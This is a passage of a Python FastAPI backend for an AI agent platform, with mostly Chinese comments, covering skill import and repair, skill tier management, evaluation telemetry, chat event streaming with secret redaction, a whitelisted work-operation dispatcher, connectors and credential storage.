            "event": str(e.get("event") or ""),
            "time": str(e.get("time") or ""),
            "context": str(e.get("context") or ""),
            "source": str(e.get("source") or ""),
            "args_preview": str(e.get("args_preview") or "")[:120],
        }
        for e in events[-200:]
    ][::-1]

    # 加载层溯源：SKILL.md 解析失败（load_failed）或静默行为改变（load_warning）的最近记录。
    # 每条附实时状态：repairable=文件存在且异常仍在；fixed=文件存在但已无此异常；
    # gone=文件已不存在（测试残留/已删除），前端据此降级展示。
    from agents.skill_repair import _classify, _verify_current_state

    raw_errors = _read_jsonl_file(EVOLUTION_DIR / "skill_load_errors.jsonl")
    load_errors = []
    for e in raw_errors[-50:][::-1]:
        item = dict(e)
        item["state"] = _verify_current_state(str(e.get("file") or ""), _classify(str(e.get("event") or ""), str(e.get("reason") or e.get("error") or "")))
        load_errors.append(item)

    return {
        "generated_at": report.get("generated_at", ""),
        "thresholds": thresholds,
        "aggregate": report.get("aggregate", {}),
        "skills": skills_out,
        "events": events_out,
        "load_errors": load_errors,
        "champion_count": len(champions) if isinstance(champions, dict) else 0,
        "has_report": bool(report),
    }


# ---------------------------------------------------------------------------
# 本机技能导入：把用户粘贴/选择的 SKILL.md 正文写成用户级技能
# （~/.zale/skills/<name>/SKILL.md）。工作区账号走
# /api/access/skills/import，按组织 / 空间 / 本人范围生成文件头。
# ---------------------------------------------------------------------------

class SkillImportRequest(BaseModel):
    name: str = Field(min_length=1, max_length=64)
    description: str = Field(default="", max_length=500)
    content: str = Field(min_length=1, max_length=60000)


@app.post("/api/skills/import")
async def skills_import(body: SkillImportRequest):
    from agents.skill_evolution import _skill_io_path
    from agents.skills import reset_skill_cache

    name = body.name.strip().lower()
    if not re.fullmatch(r"[a-z0-9][a-z0-9-]{0,47}", name):
        return JSONResponse(status_code=400, content={"ok": False, "reason_code": "skill_name_invalid"})
    content = body.content.replace("\r\n", "\n").lstrip("\ufeff")
    # 粘贴整份 SKILL.md 时只取正文；文件头由服务端生成，避免用户自带 name/scope 越权。
    if content.startswith("---"):
        _head, sep, rest = content.partition("\n---")
        if sep:
            content = rest.lstrip("-").lstrip("\n")
    if not content.strip():
        return JSONResponse(status_code=400, content={"ok": False, "reason_code": "skill_content_required"})
    description = re.sub(r"\s+", " ", re.sub(r"[:#\"'{}[\]&*!|>%@`]", " ", body.description)).strip()[:500]
    configured = env_get("ZALE_SKILLS_ROOT", "").strip()
    root = Path(configured) if configured else state_root(Path.home()) / "skills"
    directory = _skill_io_path(root / name)
    target = directory / "SKILL.md"
    if target.is_file():
        return JSONResponse(status_code=409, content={"ok": False, "reason_code": "skill_already_exists"})
    directory.mkdir(parents=True, exist_ok=True)
    staged = directory / f".i-{uuid4().hex[:12]}"
    try:
        staged.write_text(
            f"---\nname: {name}\ndescription: {description}\nversion: 1.0.0\n---\n{content.strip()}\n",
            encoding="utf-8",
        )
        os.replace(staged, target)
    finally:
        staged.unlink(missing_ok=True)
    reset_skill_cache()
    return {"ok": True, "data": {"skill": name}}


# ---------------------------------------------------------------------------
# SKILL.md 加载异常：建议修复 + 一键应用（备份 + 重载验证 + 失败回滚）
# ---------------------------------------------------------------------------

class RepairRequest(BaseModel):
    file: str
    event: str
    reason: str = ""


def _allowed_repair_roots() -> list[Path]:
    """修复端点允许的 skills 根：项目级 + 用户级 .zale/skills。"""
    return [
        state_root(Path.cwd()) / "skills",
        state_root(Path.home()) / "skills",
    ]


def _is_allowed_repair_file(file_str: str) -> bool:
    """只允许 skills 根内的 .md 文件：拒绝任意路径读写与 .bak 残留越界。"""
    if not isinstance(file_str, str) or not file_str.strip():
        return False
    path = Path(file_str)
    if path.suffix.lower() != ".md":
        return False
    try:
        target = path.resolve()
    except OSError:
        return False
    for root in _allowed_repair_roots():
        try:
            resolved_root = root.resolve()
        except OSError:
            continue
        if target == resolved_root or resolved_root in target.parents:
            return True
    return False


@app.post("/api/skills/repair/suggest")
async def repair_suggest(req: RepairRequest):
    from agents.skill_repair import build_repair_suggestion

    if not _is_allowed_repair_file(req.file):
        return {"available": False, "why": "文件不在允许的 skills 目录内（仅支持 .zale/skills 下的 .md）"}
    suggestion = build_repair_suggestion(req.file, req.event, req.reason)
    return suggestion


@app.post("/api/skills/repair/apply")
async def repair_apply(req: RepairRequest, request: Request):
    from agents.skill_repair import apply_repair, _classify

    denied = _require_hosted_admin(request)
    if denied:
        return JSONResponse(status_code=_admin_denial_status(denied), content=denied)
    if not _is_allowed_repair_file(req.file):
        return {"ok": False, "error": "文件不在允许的 skills 目录内（仅支持 .zale/skills 下的 .md）"}
    kind = _classify(req.event, req.reason)
    result = apply_repair(req.file, kind)
    if result.get("ok"):
        # 修复成功后刷新 skill 缓存，让新文件立即进入检索语料。
        # 刷新失败必须回传：否则用户看到"修复成功"却要重启才生效（状态不一致）。
        try:
            from agents.skills import reset_skill_cache

            reset_skill_cache()
        except Exception as error:  # noqa: BLE001
            detail = f"{type(error).__name__}: {error}"[:200]
            result["cacheRefreshError"] = detail
            result["hint"] = "修复已写入磁盘但缓存未刷新，需重启服务才会生效"
            print(f"[repair] cache refresh failed: {detail}")
    return result


# ---------------------------------------------------------------------------
# 部署分区：experimental/staging/core 观测 + 人工操作（promote/rollback/core）
# ---------------------------------------------------------------------------

class TierActionRequest(BaseModel):
    skill: str
    action: str  # promote | rollback | core


@app.get("/api/skills/tiers")
async def skills_tiers_overview():
    """分区现状表 + 最近审计行（Skills 观测台展示阶段状态的最小接入）。"""
    from agents.skill_tiers import get_tier_map, tier_audit_path

    audit: list[dict] = []
    path = tier_audit_path()
    if path.is_file():
        for line in path.read_text(encoding="utf-8", errors="replace").splitlines()[-50:]:
            if not line.strip():
                continue
            try:
                row = json.loads(line)
            except Exception:
                continue
            if isinstance(row, dict):
                audit.append(row)
    return {"tiers": get_tier_map(), "audit": audit}


@app.post("/api/skills/tiers/action")
async def skills_tier_action(req: TierActionRequest, request: Request):
    """manual_promote（实验区→预发，卡实验区修订版的释放阀）/ 一键回退（预发→实验区）/ core 晋级。

    注意与 repair 端点不同：tier 是运行时 mtime 动态读，不需要 reset_skill_cache。
    hosted 模式下为管理写端点：必须带认证（W08）；普通用户不能晋级 core。
    """
    from agents import skill_tiers

    denied = _require_hosted_admin(request)
    if denied:
        return JSONResponse(status_code=_admin_denial_status(denied), content=denied)
    action = str(req.action or "").strip().lower()
    if action == "promote":
        return skill_tiers.manual_promote(req.skill)
    if action == "rollback":
        return skill_tiers.rollback(req.skill)
    if action == "core":
        return skill_tiers.manual_promote_core(req.skill)
    return {"ok": False, "error": f"unknown action: {req.action}"}


# ---------------------------------------------------------------------------
# DE-36 搜索增强：搜索状态详情与 Agent 操作（CLI 与本 API 引用同一 search ID 与证据）
# ---------------------------------------------------------------------------

class SearchActionRequest(BaseModel):
    search_id: str
    action: str  # pause | resume | cancel
    note: str = ""


@app.get("/api/skills/search")
async def skills_search_overview():
    """全部搜索命名空间摘要（只读）。完整详情按 search_id 走 /api/skills/search/detail。"""
    from eval.skill_search_eval import find_searches

    return {"searches": find_searches()}


@app.get("/api/skills/search/detail")
async def skills_search_detail(search_id: str):
    """搜索详情：状态/预算/逐 Case 得失/差异/下一动作/认证五状态/证据（同一 search ID）。"""
    from eval.skill_search_eval import build_detail_report

    try:
        return build_detail_report(search_id)
    except FileNotFoundError:
        return JSONResponse(
            status_code=404,
            content={"ok": False, "error": "search_state_not_found", "search_id": search_id},
        )


@app.post("/api/skills/search/action")
async def skills_search_action(req: SearchActionRequest, request: Request):
    """Agent 操作入口：pause/resume/cancel（跨进程 CAS 写标记）。

    resume 清除暂停标记后由持有运行组件的运行器（CLI/worker）从断点续跑
    （不重抽父代、不重扣费）；本端点不持有执行器，不直接推进控制器。
    hosted 模式下为管理写端点：必须带认证（W08），与 tiers/action 同口径。
    """
    denied = _require_hosted_admin(request)
    if denied:
        return JSONResponse(status_code=_admin_denial_status(denied), content=denied)
    from eval.skill_search_eval import SkillSearchRuntime

    runtime = SkillSearchRuntime()
    action = str(req.action or "").strip().lower()
    if action == "pause":
        return runtime.pause(req.search_id, req.note)
    if action == "resume":
        return runtime.resume(req.search_id, req.note)
    if action == "cancel":
        return runtime.cancel(req.search_id, req.note)
    return {"ok": False, "error": f"unknown action: {req.action}"}


# ---------------------------------------------------------------------------
# Evaluation：静态 Memory Benchmark 报告 + 实时 Skill Telemetry
# ---------------------------------------------------------------------------

EVAL_RESULTS_PATH = ROOT / "frontend" / "eval_results.json"

MOCK_SKILL_TELEMETRY = [
    {
        "skill": "webnovel-writing", "status": "incubating",
        "retrieved": 6, "relevant": 0, "used": 0,
        "used_rate": 0.0, "relevance_rate": 0.0,
        "last_reason": "Skill is for writing Chinese web novels, but the user request is about reading a PDF.",
        "last_promotion": {"decision": "discard", "reason": "retrieval evidence insufficient: 6 retrieved, 0 relevant", "time": "2026-09-10T08:12:00Z"},
    },
    {
        "skill": "code-review-checklist", "status": "watch",
        "retrieved": 21, "relevant": 13, "used": 7,
        "used_rate": 0.33, "relevance_rate": 0.62,
        "last_reason": "User asked for a refactor review; checklist applied with 9/11 items.",
        "last_promotion": {"decision": "merge", "reason": "rule extracted from explicit user feedback, merged v3 -> v4", "time": "2026-09-11T14:40:00Z"},
    },
    {
        "skill": "api-mock-contract", "status": "healthy",
        "retrieved": 18, "relevant": 14, "used": 9,
        "used_rate": 0.5, "relevance_rate": 0.78,
        "last_reason": "Contract-first mock generation matched the request; tests generated and passed.",
        "last_promotion": {"decision": "add", "reason": "new reusable rule from feedback, promoted to healthy after replay 3/3", "time": "2026-09-12T02:05:00Z"},
    },
]


@app.get("/api/eval/report")
async def eval_report():
    """静态 Memory Benchmark（LoCoMo）报告。"""
    data = _read_json_file(EVAL_RESULTS_PATH)
    if not data:
        return {"has_data": False}
    return {"has_data": True, **data}


@app.get("/api/eval/skills")
async def eval_skills():
    """实时 Skill 遥测：状态、使用率与最近一次 promotion 决策。

    优先读真实评测审计产物；无产物（公开演示环境）回退 mock 数据。
    """
    report = _read_json_file(EVOLUTION_DIR / "online_eval_report.json")
    usage_stats = _read_json_file(EVOLUTION_DIR / "skill_usage_stats.json") or {}
    if report and report.get("skills"):
        out = []
        for item in report["skills"]:
            name = str(item.get("skill") or "")
            usage = usage_stats.get(name, {}) if isinstance(usage_stats, dict) else {}
            last_action = str(item.get("last_action") or "")
            out.append({
                "skill": name,
                "status": str(item.get("status") or ""),
                "retrieved": int(item.get("retrieved", 0) or 0),
                "relevant": int(item.get("relevant", 0) or 0),
                "used": int(item.get("used", 0) or 0),
                "used_rate": float(item.get("used_rate", 0.0) or 0.0),
                "relevance_rate": float(item.get("relevance_rate", 0.0) or 0.0),
                "last_reason": str(usage.get("last_reason") or "")[:200],
                "last_promotion": {
                    "decision": last_action or "none",
                    "reason": "; ".join(item.get("reasons") or [])[:200],
                    "time": str(item.get("last_time") or ""),
                },
            })
        return {"mock": False, "skills": out}
    return {"mock": True, "skills": MOCK_SKILL_TELEMETRY}


@app.get("/api/health")
async def health():
    """运行事实。``reasoning_effort`` 供前端模型胶囊显示服务端档位（FE-R3-02）。

    服务端目前没有独立的推理强度配置项（Agent 只接 ``thinking`` 开关，没有
    ``reasoning_effort`` 档位），因此这里如实上报空串 —— 前端把空串当「无档位」
    并只显示模型名。协议是「键恒存在，值 ∈ 档位集合 或 空串」，将来接入真实
    配置项时只需改 ``_server_reasoning_effort()`` 的取数，不改接口形状。
    """
    return {
        "ok": True,
        "model": MODEL,
        "protocol": "openai-compatible" if USE_OPENAI else "anthropic",
        "sessions": len(AGENTS),
        "public_demo": PUBLIC_DEMO,
        # 服务端是否自带模型配置（false = 纯 BYOK 部署，要求用户在前端填 key）
        "server_configured": bool(API_KEY),
        # 服务端共享额度是否「默认」可用（false = 有配置但不回落，用户仍须自带 key）。
        # 语义拆分：server_configured 只说"有共享额度"，server_key_default 才说"默认会用"。
        "server_key_default": bool(ALLOW_SERVER_KEY and API_KEY),
        # 当前服务端推理强度档位；无配置项时为空串（键必须存在，前端在读）。
        "reasoning_effort": _server_reasoning_effort(),
        # 语音转写后端：remote（配置了转写服务）/ local（本机 Whisper）/ 空串 = 这台服务器语音关闭
        "voice_transcription": _ASR_BACKEND,
    }


@app.post("/api/stop")
async def stop(req: StopRequest, request: Request):
    _reject_unsafe_session_id(req.session_id)
    # hosted 模式：stop 属于跨 session 管理动作（A 主体不能停 B 主体的会话），需要认证。
    denied = _require_hosted_admin(request, session_id=req.session_id)
    if denied:
        return JSONResponse(status_code=_admin_denial_status(denied), content=denied)
    agent = AGENTS.get(req.session_id)
    if agent:
        agent.abort()
        return {"ok": True}
    return {"ok": False}


def _resolve_chat_references(req: "ChatRequest", request: Request):
    """EH-10: read referenced docs/attachments under the caller's authority.

    Returns (prompt_message, consumed) where ``consumed`` is a compact report
    (no file bodies) suitable for an SSE event.  Resolution failures are
    *reported*, never silently dropped: the model is told the reference failed,
    and the client gets a machine-readable reason_code.
    """
    from zale.work.reference_context import (
        build_reference_prompt, consumption_report, resolve_attachment_reference,
        resolve_document_reference,
    )

    refs = []
    doc_refs = req.document_refs or []
    att_refs = req.attachment_refs or []
    if not doc_refs and not att_refs:
        return req.message, []
    principal = _hosted_principal(request)
    for kind, submitted in (("document", doc_refs), ("attachment", att_refs)):
        for index, ref in enumerate(submitted):
            valid = isinstance(ref, dict)
            fields = ref if valid else {}
            fallback_id = fields.get("doc_id" if kind == "document" else "attachment_id")
            ref_id = str(fields.get("ref_id") or fallback_id or f"{kind}:{index}")
            name = str(fields.get("name") or "")
            if index >= 20 or not valid:
                result = {"kind": kind, "ref_id": ref_id, "name": name, "version": "",
                          "status": "failed", "content": "",
                          "reason_code": ("reference_count_limit" if index >= 20
                                          else "reference_invalid")}
            else:
                try:
                    if kind == "document":
                        with _docs_session() as session:
                            result = resolve_document_reference(
                                session, doc_id=str(ref.get("doc_id") or ""),
                                principal=principal, revision=ref.get("revision"),
                                name=name, ref_id=ref_id)
                    else:
                        result = resolve_attachment_reference(
                            _ATTACHMENTS_DIR,
                            attachment_id=str(ref.get("attachment_id") or ""),
                            id_pattern=_ATTACHMENT_ID_RE, principal=principal,
                            sha256=str(ref.get("sha256") or ""), name=name, ref_id=ref_id)
                except Exception as error:  # noqa: BLE001 - isolate each reference
                    result = {"kind": kind, "ref_id": ref_id, "name": name, "version": "",
                              "status": "failed", "content": "",
                              "reason_code": f"resolve_error:{type(error).__name__}"}
            result["source_index"] = index
            refs.append(result)
    return build_reference_prompt(refs, req.message), consumption_report(refs)


@app.post("/api/chat")
async def chat(req: ChatRequest, request: Request):
    session_id = req.session_id
    _reject_unsafe_session_id(session_id)
    LOCKS.setdefault(session_id, asyncio.Lock())
    lock = LOCKS[session_id]

    # EH-10: resolve structured references before the turn starts.  This is
    # synchronous filesystem/SQLite work, kept small (20 refs cap).
    prompt_message, consumed_refs = _resolve_chat_references(req, request)

    # 请求期按真实绑定地址修正自动批准（修复 uvicorn --host 0.0.0.0 与 BIND_HOST 脱节）
    auto_confirm_on = _effective_auto_confirm(request.scope.get("server"))

    queue: asyncio.Queue = asyncio.Queue()
    token = _current_queue.set(queue)

    async def live_stream():
        started = time.time()
        # EH-12：引用优先。有效引用等同于"已配置 key"，但服务端从不同渠道取明文；
        # 引用无效时按拒绝处理（不能假装已配置去换服务端代付）。
        _principal = _hosted_principal(request)
        secret_value = (_secret_ref_value(req.api_secret_ref, principal=_principal)
                        if req.api_secret_ref else None)
        req_key = (req.api_key or "").strip() or (secret_value or "")
        # 本地/回环 api_base（如本地 Ollama）通常免 key：允许不带 key（ZALE_ALLOW_LOCAL_NO_KEY 可关）。
        local_base = LOCAL_NO_KEY_OK and _is_local_api_base((req.api_base or "").strip() or API_BASE)
        if not req_key and not (ALLOW_SERVER_KEY and API_KEY) and not local_base:
            # BYOK 缺失且未显式开启服务端共享额度回落：拒绝，不静默计费服务端 key
            if req.api_secret_ref:
                reason = "凭据引用无效或已失效，请在模型设置中重新保存"
            elif API_KEY and not ALLOW_SERVER_KEY:
                reason = "服务端已配置共享额度，但默认不再回落使用（ZALE_ALLOW_SERVER_KEY=1 可显式开启）"
            else:
                reason = "服务端未配置模型 key"
            yield _sse({"type": "error", "data": redact(
                f"未配置模型 API key：点击左下角「模型设置」填入你自己的 API 配置（{reason}）")})
            yield _sse({"type": "end"})
            return
        yield _sse({"type": "start", "model": (req.model or "").strip() or MODEL})
        # EH-10：引用消费回执。每个引用有明确 consumed/failed 与版本摘要，不含正文；
        # 失败引用不会被静默当作已读，前端可据此提示用户移除或重试。
        if consumed_refs:
            # One complete receipt frame. The read window stays backwards compatible;
            # excess entries have explicit receipts and never enter a resolver.
            processed = [item for item in consumed_refs
                         if item.get("reason_code") != "reference_count_limit"]
            rejected = [item for item in consumed_refs
                        if item.get("reason_code") == "reference_count_limit"]
            receipt = {"type": "references", "data": processed}
            if rejected:
                receipt["rejected_references"] = rejected
            yield _sse(receipt)
        # 对外/通配绑定判定（与 auto_confirm 修正同源）：用于 acceptEdits 的安全门降级
        _server = request.scope.get("server")
        exposed_bind = _is_exposed_bind(
            _server[0] if isinstance(_server, (tuple, list)) and _server else None
        )
        mode = _gate_permission_mode(_safe_permission_mode(req.permission_mode),
                                     auto_confirm_on, exposed_bind)
        try:
            async with lock:
                RUNNING[session_id] = True
                agent = _get_agent(session_id, mode, req.api_base, req.api_key, req.model,
                                   auto_confirm_enabled=auto_confirm_on,
                                   secret_ref=req.api_secret_ref,
                                   principal=_principal,
                                   resolved_key=secret_value)
                # 本轮执行链的标识：右侧栏 taskActivity 按 turn 读它。
                turn_id = f"{session_id}:{int(time.time() * 1000)}"
                _owner = str((_principal or {}).get("subject") or "").strip()
                _activity_append(session_id, turn_id, {
                    "kind": "prompt",
                    "at": _activity_now(),
                    "text": redact(req.message[:2000]),
                }, owner=_owner)
                chat_task = asyncio.create_task(agent.chat(prompt_message))
                while True:
                    get_event = asyncio.create_task(queue.get())
                    done, _ = await asyncio.wait(
                        {get_event, chat_task}, return_when=asyncio.FIRST_COMPLETED
                    )
                    if get_event.done() and not get_event.cancelled():
                        event = get_event.result()
                        _record_activity_event(session_id, turn_id, event, owner=_owner)
                        yield _sse(event)
                    elif not get_event.done():
                        get_event.cancel()
                    if chat_task.done():
                        break
                    while not queue.empty():
                        event = queue.get_nowait()
                        _record_activity_event(session_id, turn_id, event, owner=_owner)
                        yield _sse(event)
                try:
                    await chat_task
                except Exception as error:  # noqa: BLE001
                    failure = {"type": "error",
                               "data": redact(f"{type(error).__name__}: {error}")}
                    _record_activity_event(session_id, turn_id, failure, owner=_owner)
                    yield _sse(failure)
                summary = {
                    "type": "done",
                    "tokens": agent.get_token_usage(),
                    "turns": agent.current_turns,
                    "elapsed": round(time.time() - started, 1),
                    # 会话保存失败必须让前端可见（脱敏原因，不含路径以外的隐私）。
                    # 旧实现把保存异常静默吞掉，用户只会觉得"历史莫名丢了"。
                    "saveError": getattr(agent, "last_save_error", "") or "",
                }
                _record_activity_event(session_id, turn_id, summary, owner=_owner)
                yield _sse(summary)
        finally:
            RUNNING[session_id] = False
            try:
                _current_queue.reset(token)
            except ValueError:
                # agent.chat 的后台任务可能切换了 asyncio Context，导致 token
                # 无法在当前 Context 中 reset；直接清空当前值即可。
                _current_queue.set(None)
            while not queue.empty():
                yield _sse(queue.get_nowait())
            yield _sse({"type": "end"})

    return StreamingResponse(
        live_stream(),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )


# SSE 事件类型里**唯一**允许原样保留「类哈希长串」的是 ``text``：它是模型正文
# 增量，本仓库界面天然会显示 40 位 commit / sha256，把裸 hex 当密钥吞掉属于误伤
# （正文里的 ``sk-*`` / ``Bearer`` / ZALE_* 赋值仍会被替换）。
# 其余**全部**事件（error/warn/info/tool_result/tool_call/cost/done/references…）
# 一律走完整规则——那才是凭据最容易回显的位置，不能为了显示好看放松。
# 注意：**落盘**（活动链）始终走完整规则，界面显示宽松、磁盘记录严格。
_SSE_ALLOW_HASH_LIKE = frozenset({"text"})


def _redact_sse_event(payload: dict) -> dict:
    """SSE 推送前的唯一脱敏入口（``_sse`` 内部调用，单点收口无分支可绕过）。

    见 ``zale/redaction.py`` 的模块 docstring：所有 ``yield _sse(...)``
    ——包括 agent ``_emit`` 主事件流、未配置 key 的提示、``chat_task`` 异常、
    finally 排空队列——都会经过这里，避免"某个分支忘了套 redact"的漏点。
    """
    if not isinstance(payload, dict):
        return payload
    kind = str(payload.get("type") or "")
    return redact_data(payload, hash_like=kind not in _SSE_ALLOW_HASH_LIKE)


def _sse(payload: dict) -> str:
    return f"data: {json.dumps(_redact_sse_event(payload), ensure_ascii=False)}\n\n"


# ---------------------------------------------------------------------------
# DE-28 工作台：统一走 zale/api.py 契约层，不在 Web 层重复业务判定。
# 数据库未配置时返回可读信封（database_not_configured），不假装空数据。
# ---------------------------------------------------------------------------

_WORK_API = None


class _WorkUnavailable(Exception):
    def __init__(self, code: str, detail: str = ""):
        self.code = code
        self.detail = detail


def _get_work_api():
    global _WORK_API
    if _WORK_API is not None:
        return _WORK_API
    try:
        from zale.config import resolve_config
        config = resolve_config()
    except ValueError:
        raise _WorkUnavailable("database_not_configured") from None
    try:
        from zale.api import open_api
    except Exception as error:  # noqa: BLE001 — 运行时缺依赖要可见
        raise _WorkUnavailable("runtime_unavailable",
                               f"{type(error).__name__}: {error}") from None
    _WORK_API = open_api(config.database_url,
                         artifacts_dir=config.artifacts_dir or (ROOT / "data" / "api-artifacts"),
                         # DE-13：正式组织（hosted）验收强制可信检查回执；
                         # 本地单用户保留 grace（按装配传入，不改全局环境）
                         acceptance_policy=("strict" if DEPLOYMENT_MODE == "hosted" or WORKSPACE_MANAGED
                                            else None))
    return _WORK_API


# op → (WorkApi 方法, 允许透传的参数名)；白名单外参数丢弃，不透传任意 kwargs
_WORK_OPS = {
    "set_budget_limit": ("set_budget_limit", ("org_id", "space_id", "limit_tokens", "actor")),
    "skills_view": ("skills_view", ("org_id", "space_id", "tenant", "owner", "legacy")),
    "schema": ("schema", ()),
    "work_view": ("work_view", ("tenant", "owner", "org_id")),
    "get_work_item": ("get_work_item", ("task_id",)),
    "create_work_item": ("create_work_item",
                         ("tenant", "owner", "title", "action", "chat_id", "goal",
                          "acceptance", "assignee_id", "assignee_name", "workflow_kind",
                          "org_id", "space_id", "due_text", "source_refs",
                          "idempotency_key")),
    "transition_work_item": ("transition_work_item",
                             ("task_id", "to_state", "actor", "reason", "expected_revision")),
    "pause_work_item": ("pause_work_item", ("task_id", "actor", "reason")),
    "complete_work_item": ("complete_work_item",
                           ("task_id", "actor", "evidence_message_ids")),
    "cancel_work_item": ("cancel_work_item", ("task_id", "actor", "reason")),
    "request_clarification": ("request_clarification", ("task_id", "actor", "question")),
    "resolve_clarification": ("resolve_clarification",
                              ("task_id", "actor", "answer_message_id")),
    "submit_supplement": ("submit_supplement", ("task_id", "event_id", "note", "actor")),
    "set_work_timer": ("set_work_timer", ("task_id", "note", "kind", "due_at", "rule", "actor")),
    "cancel_work_timer": ("cancel_work_timer", ("task_id", "timer_id", "actor")),
    "list_work_timers": ("list_work_timers", ("task_id", "actor")),
    "run_request_payload": ("run_request_payload", ("task_id", "brief")),
    "start_run": ("start_run", ("task_id", "actor_id", "brief", "mode", "output_root",
                                "idempotency_key")),
    "pause_run": ("pause_run", ("run_id",)),
    "request_acceptance": ("request_acceptance", ("task_id", "run_id", "requester")),
    "review_acceptance": ("review_acceptance",
                          ("task_id", "run_id", "reviewer", "verdict", "notes")),
    "learning_action": ("learning_action", ("task_id", "evidence_id", "action", "actor")),
    "sync_knowledge": ("sync_knowledge", ("org_id", "space_id", "tenant", "actor")),
    "submit_approval": ("submit_approval",
                        ("org_id", "actor_id", "target_type", "target_id",
                         "target_revision", "payload", "actions", "grantee_id",
                         "expires_at")),
    "get_approval": ("get_approval", ("decision_id",)),
    "approvals_view": ("approvals_view", ("org_id",)),
    "revoke_approval": ("revoke_approval",
                        ("org_id", "actor_id", "target_type", "target_id")),
    "search_knowledge": ("search_knowledge",
                         ("space_id", "subject", "owner_scope", "include_private")),
    "view_evidence": ("view_evidence", ("task_id",)),
    "view_cost": ("view_cost", ("org_id", "space_id", "principal_id")),
    "view_health": ("view_health", ("org_id",)),
    "agent_identity": ("agent_identity", ("org_id", "subject")),
}


# 受信 Principal 通道（N01）：hosted 模式下**所有** work op 都进入同一 Principal
# 服务——读操作按目标归属组织/当事人校验可见性，写操作按动作 grant 校验，
# actor/requester/reviewer 只从受信会话解析。principal 为 None（local 模式/CLI）
# 时保持既有行为。正文 params 里出现 principal 一律丢弃（白名单不含该键），
# 权限主体不可能从请求正文注入。



_CONNECTOR_OPS = {
    "connectors_view": ("org_id",),
    "connect_provider": ("provider", "toolkit_slug", "auth_config_id", "org_id"),
    "connection_status": ("connection_id",),
    "revoke_connection": ("connection_id", "actor", "confirm"),
    "authorize_external_read": ("connection_id", "resource", "params", "revision", "confirm"),
    "import_external_documents": ("connection_id", "resource", "params", "method", "body"),
}
_WORK_OPS.update({name: (name, fields) for name, fields in _CONNECTOR_OPS.items()})


async def _connector_call(request, op, params):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    if (getattr(request.state, "workspace_principal", None) is not None
            and op in {"import_external_documents", "authorize_external_read"}):
        return JSONResponse(status_code=403, content={"ok": False, "reason_code": "workspace_use_delegation"})
    return await asyncio.to_thread(work_dispatch, op, params, principal=principal)


@app.post("/api/connectors/connect")
async def connector_connect(request: Request, payload: dict):
    return await _connector_call(request, "connect_provider", payload)


@app.get("/api/connectors/status")
async def connector_status(request: Request, connection_id: str):
    return await _connector_call(request, "connection_status", {"connection_id": connection_id})


@app.post("/api/connectors/revoke")
async def connector_revoke(request: Request, payload: dict):
    return await _connector_call(request, "revoke_connection", payload)


@app.post("/api/connectors/authorize")
async def connector_authorize(request: Request, payload: dict):
    return await _connector_call(request, "authorize_external_read", payload)


@app.post("/api/connectors/import")
async def connector_import(request: Request, payload: dict):
    return await _connector_call(request, "import_external_documents", payload)


def work_dispatch(op: str, params: dict, principal=None) -> dict:
    """统一派发：路由与离线测试都走这里（同一判定，无第二实现）。

    先校验操作名（Agent 拿到确定的 unknown_operation），再解析数据源可用性。
    principal 非空（hosted 模式受信主体）时注入 Principal 通道。
    """
    if op in _CONNECTOR_OPS:
        from zale.api import WorkApi
        if not isinstance(params, dict) or params.keys() - set(_CONNECTOR_OPS[op]):
            return WorkApi._fail("invalid_connector_parameters")
        for key, value in params.items():
            if key not in {"params", "confirm", "revision", "body"} and not isinstance(value, str):
                return WorkApi._fail("invalid_connector_parameters")
        if "revision" in params and type(params["revision"]) is not int:
            return WorkApi._fail("invalid_connector_parameters")
        required = {"connect_provider": {"provider"}, "connectors_view": set(),
                    "authorize_external_read": {"connection_id", "resource", "revision"},
                    "import_external_documents": {"connection_id", "resource"}}
        if not all(params.get(k) for k in required.get(op, {"connection_id"})):
            return WorkApi._fail("invalid_connector_parameters")
    entry = _WORK_OPS.get(op)
    if entry is None:
        return {
            "ok": False, "data": {"detail": {"op": op}}, "reason_code": "unknown_operation",
            "retryable": False, "next_action": "check_api_schema", "evidence_refs": [],
        }
    try:
        api = _get_work_api()
    except _WorkUnavailable as exc:
        return {
            "ok": False,
            "data": {"detail": {"error": exc.detail} if exc.detail else {}},
            "reason_code": exc.code,
            "retryable": False,
            "next_action": "configure_evo_harness_database_url",
            "evidence_refs": [],
        }
    name, allowed = entry
    method = getattr(api, name)
    try:
        kwargs = {key: params[key] for key in allowed
                  if key in params and params[key] is not None}
        if principal is not None and principal.get("tenant") and "tenant" in allowed:
            kwargs["tenant"] = principal["tenant"]
        if principal is not None:
            kwargs["principal"] = principal
        return method(**kwargs)
    except ValueError as error:
        from zale.api import WorkApi
        return WorkApi._convert(error)


class WorkOpRequest(BaseModel):
    op: str
    params: dict = {}


@app.get("/api/work/capabilities")
async def work_capabilities(request: Request):
    from server.capabilities import runtime_capabilities

    principal, denied = (None, None) if PUBLIC_DEMO else _work_gate(request)
    if denied is not None:
        return denied
    return {"ok": True, "data": runtime_capabilities(
        hosted=_request_is_hosted(request), managed=WORKSPACE_MANAGED or
        getattr(request.state, "workspace_principal", None) is not None,
        demo=PUBLIC_DEMO, principal=principal)}


@app.get("/api/work/schema")
async def work_schema(request: Request):
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    return work_dispatch("schema", {}, principal=principal)


# ── EH-12：凭据引用管理（只收发引用与元数据，永不返回明文） ──

class CredentialSave(BaseModel):
    provider: str = Field(default="", max_length=64)
    purpose: str = Field(default="", max_length=200)
    value: str = Field(min_length=1, max_length=8192)
    secret_id: str = Field(default="", max_length=64)
    allowed_actions: list[str] = []
    allowed_targets: list[str] = []
    expires_at: str = ""


class CredentialRef(BaseModel):
    secret_id: str = Field(min_length=1, max_length=64)


def _credential_store_or_error():
    from zale.credentials import SecretError, SecretStore, default_root
    try:
        return SecretStore(default_root()), None
    except SecretError as exc:
        return None, {"ok": False, "reason_code": exc.code, "data": None}
    except Exception:  # noqa: BLE001
        return None, {"ok": False, "reason_code": "secret_backend_unavailable", "data": None}


@app.post("/api/credentials")
async def credentials_save(request: Request, payload: CredentialSave):
    """保存/轮换一个凭据。值只进加密存储，响应里只有引用与元数据。"""
    principal, denied = _work_gate(request)
    if denied is not None:
        return denied
    subject = str((principal or {}).get("subject") or "").strip()
    if not subject:
        # local 单用户模式没有 Principal；用部署身份兜底，保证凭据可撤销。
        subject = "local-owner"
    store, error = _credential_store_or_error()
    if error:
        return error
    from zale.credentials import SecretError
    try:
        from datetime import datetime
        expires = datetime.fromisoformat(payload.expires_at) if payload.expires_at else None
        ref = store.put(
            value=payload.value, subject=subject,
